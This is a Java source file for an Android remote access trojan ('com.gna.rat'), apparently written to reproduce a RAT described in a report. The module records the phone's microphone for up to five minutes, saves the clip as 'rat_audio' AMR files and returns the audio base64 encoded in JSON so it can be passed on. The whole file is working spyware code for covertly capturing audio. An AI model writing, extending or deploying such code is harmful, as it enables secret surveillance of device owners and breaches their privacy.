package com.gna.rat;

import android.content.Context;
import android.media.MediaRecorder;
import android.os.Environment;

import org.json.JSONObject;

import java.io.File;

/**
 * Microphone module (report Table 3.3, record_audio).
 *
 * Uses MediaRecorder to produce an AMR clip, as the report specifies.
 * The recording is written to external storage and returned base64 encoded.
 */
public final class MicModule {

    private MicModule() {
    }

    private static final int MAX_SECONDS = 300;

    public static JSONObject record(Context ctx, int seconds) {
        JSONObject out = new JSONObject();
        int secs = seconds > 0 ? Math.min(seconds, MAX_SECONDS) : 10;
        File outFile = null;
        MediaRecorder rec = null;
        try {
            File dir = Environment.getExternalStoragePublicDirectory(
                    Environment.DIRECTORY_MUSIC);
            if (dir == null) {
                dir = ctx.getExternalFilesDir(null);
            }
            if (dir == null) {
                dir = ctx.getFilesDir();
            }
            if (!dir.exists() && !dir.mkdirs()) {
                Json.put(out, "error", "cannot create output directory");
                return out;
            }
            outFile = new File(dir, "rat_audio_" + System.currentTimeMillis() + ".amr");

            rec = new MediaRecorder();
            rec.setAudioSource(MediaRecorder.AudioSource.MIC);
            rec.setOutputFormat(MediaRecorder.OutputFormat.AMR_NB);
            rec.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            rec.setOutputFile(outFile.getAbsolutePath());
            rec.prepare();
            rec.start();

            Thread.sleep(secs * 1000L);

            rec.stop();
            rec.release();
            rec = null;

            if (!outFile.exists() || outFile.length() == 0) {
                Json.put(out, "error", "recording produced no data");
                return out;
            }

            byte[] data = new byte[(int) outFile.length()];
            try (java.io.FileInputStream in =
                         new java.io.FileInputStream(outFile)) {
                int off = 0;
                while (off < data.length) {
                    int r = in.read(data, off, data.length - off);
                    if (r < 0) {
                        break;
                    }
                    off += r;
                }
            }
            Json.put(out, "path", outFile.getAbsolutePath());
            Json.put(out, "seconds", secs);
            Json.put(out, "size", data.length);
            Json.put(out, "format", "amr");
            Json.put(out, "base64", android.util.Base64.encodeToString(data,
                    android.util.Base64.NO_WRAP));
        } catch (Throwable t) {
            Json.put(out, "error", String.valueOf(t.getMessage()));
        } finally {
            if (rec != null) {
                try {
                    rec.release();
                } catch (Throwable ignored) {
                }
            }
        }
        return out;
    }
}